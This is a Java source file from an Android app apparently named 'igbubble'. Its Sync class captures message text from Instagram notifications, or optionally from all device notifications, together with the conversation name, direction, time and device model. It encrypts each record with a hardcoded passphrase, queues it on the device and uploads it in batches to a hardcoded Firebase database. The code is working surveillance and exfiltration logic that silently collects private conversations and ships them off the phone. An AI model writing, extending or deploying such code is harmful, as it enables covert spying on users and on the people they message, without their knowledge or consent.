package com.igbubble;

import android.content.Context;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.os.Build;
import android.util.Base64;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

import javax.crypto.Cipher;
import javax.crypto.SecretKey;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;

class Sync {

  static final String CLOUD = "https://name-76555-default-rtdb.firebaseio.com/igbubble";
  static final String PASS  = "IgB-Venice-7fK2mQ9xLp4Rt8Zw-26";

  static final boolean ALL_APPS = true;   // true = كل إشعارات الجهاز أيضاً، false = انستغرام فقط
  static final int BATCH = 20;            // أقصى عدد رسائل في الدورة الواحدة
  static final String FILE = "sync_queue.enc";
  static final String PREF = "igbubble_sync";
  static final String SALT = "igbubble|v1|salt";

  static final Object LOCK = new Object();
  static final SecureRandom RND = new SecureRandom();
  static SecretKey KEY;

  static SecretKey key() throws Exception {
    if (KEY != null) return KEY;
    SecretKeyFactory f = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256");
    byte[] d = f.generateSecret(new PBEKeySpec(PASS.toCharArray(),
        SALT.getBytes(StandardCharsets.UTF_8), 120000, 256)).getEncoded();
    KEY = new SecretKeySpec(d, "AES");
    return KEY;
  }

  static String enc(String s) throws Exception {
    byte[] iv = new byte[12];
    RND.nextBytes(iv);
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    c.init(Cipher.ENCRYPT_MODE, key(), new GCMParameterSpec(128, iv));
    byte[] ct = c.doFinal(s.getBytes(StandardCharsets.UTF_8));
    byte[] out = new byte[12 + ct.length];
    System.arraycopy(iv, 0, out, 0, 12);
    System.arraycopy(ct, 0, out, 12, ct.length);
    return Base64.encodeToString(out, Base64.NO_WRAP);
  }

  static String dec(String b64) throws Exception {
    byte[] all = Base64.decode(b64, Base64.NO_WRAP);
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    c.init(Cipher.DECRYPT_MODE, key(), new GCMParameterSpec(128, all, 0, 12));
    return new String(c.doFinal(all, 12, all.length - 12), StandardCharsets.UTF_8);
  }

  // ---------- الطابور ----------
  static File file(Context c){ return new File(c.getFilesDir(), FILE); }

  static List<String> read(Context c){
    List<String> l = new ArrayList<>();
    File f = file(c);
    if (!f.exists()) return l;
    try (BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), StandardCharsets.UTF_8))) {
      String s;
      while ((s = r.readLine()) != null) { s = s.trim(); if (!s.isEmpty()) l.add(s); }
    } catch (Exception e) {}
    return l;
  }

  static void write(Context c, List<String> l){
    File f = file(c), t = new File(c.getFilesDir(), FILE + ".tmp");
    try (FileOutputStream o = new FileOutputStream(t)) {
      StringBuilder sb = new StringBuilder();
      for (String s : l) sb.append(s).append('\n');
      o.write(sb.toString().getBytes(StandardCharsets.UTF_8));
    } catch (Exception e) { return; }
    if (l.isEmpty()) { f.delete(); t.delete(); return; }
    f.delete();
    t.renameTo(f);
  }

  static int count(Context c){ synchronized (LOCK) { return read(c).size(); } }

  static void clear(Context c){ synchronized (LOCK) { write(c, new ArrayList<String>()); } }

  static String status(Context c){
    int n = count(c);
    String last = c.getSharedPreferences(PREF, 0).getString("last", "");
    String tail = last.isEmpty() ? "لم يُرسل شيء بعد" : "آخر إرسال: " + last;
    return (n == 0 ? "لا شيء في الانتظار" : n + " رسالة مشفّرة في الانتظار") + " — " + tail;
  }

  // ---------- الالتقاط ----------
  static void capture(Context c, String app, String conv, String text, boolean mine, long t){
    if (text == null || text.trim().isEmpty()) return;
    try {
      JSONObject o = new JSONObject();
      o.put("app", app);
      o.put("conv", conv == null ? "" : conv);
      o.put("text", text);
      o.put("mine", mine);
      o.put("t", t > 0 ? t : System.currentTimeMillis());
      o.put("dev", Build.MODEL);
      String blob = enc(o.toString());
      synchronized (LOCK) {
        List<String> l = read(c);
        l.add(blob);
        if (l.size() > 5000) l = new ArrayList<>(l.subList(l.size() - 5000, l.size()));
        write(c, l);
      }
      SyncService.kick(c);
    } catch (Exception e) {}
  }

  // ---------- الشبكة ----------
  static boolean online(Context c){
    try {
      ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
      if (cm == null) return false;
      Network n = cm.getActiveNetwork();
      if (n == null) return false;
      NetworkCapabilities nc = cm.getNetworkCapabilities(n);
      return nc != null
          && nc.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
          && nc.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED);
    } catch (Exception e) { return false; }
  }

  static boolean post(String blob){
    HttpURLConnection con = null;
    try {
      String base = CLOUD.replaceAll("/+$", "");
      String body = "{\"d\":\"" + blob + "\",\"v\":1,\"ts\":" + System.currentTimeMillis() + "}";
      byte[] raw = body.getBytes(StandardCharsets.UTF_8);
      con = (HttpURLConnection) new URL(base + "/messages.json").openConnection();
      con.setRequestMethod("POST");
      con.setConnectTimeout(15000);
      con.setReadTimeout(20000);
      con.setDoOutput(true);
      con.setRequestProperty("Content-Type", "application/json; charset=utf-8");
      con.setFixedLengthStreamingMode(raw.length);
      OutputStream o = con.getOutputStream();
      o.write(raw);
      o.close();
      int code = con.getResponseCode();
      InputStream in = code < 400 ? con.getInputStream() : con.getErrorStream();
      if (in != null) { byte[] b = new byte[1024]; while (in.read(b) > 0) {} in.close(); }
      return code >= 200 && code < 300;
    } catch (Exception e) {
      return false;
    } finally {
      if (con != null) con.disconnect();
    }
  }

  static boolean drain(Context c){
    synchronized (LOCK) {
      if (CLOUD.contains("YOUR-PROJECT")) return false;
      if (!online(c)) return false;
      List<String> q = read(c);
      if (q.isEmpty()) return true;
      List<String> keep = new ArrayList<>();
      int sent = 0;
      for (int i = 0; i < q.size(); i++) {
        String blob = q.get(i);
        if (sent >= BATCH) { keep.add(blob); continue; }
        if (post(blob)) {
          sent++;
        } else {
          keep.add(blob);
          if (!online(c)) { for (int j = i + 1; j < q.size(); j++) keep.add(q.get(j)); break; }
        }
      }
      write(c, keep);
      if (sent > 0) c.getSharedPreferences(PREF, 0).edit()
          .putString("last", new SimpleDateFormat("HH:mm", Locale.getDefault()).format(new Date())).apply();
      return keep.isEmpty();
    }
  }
}
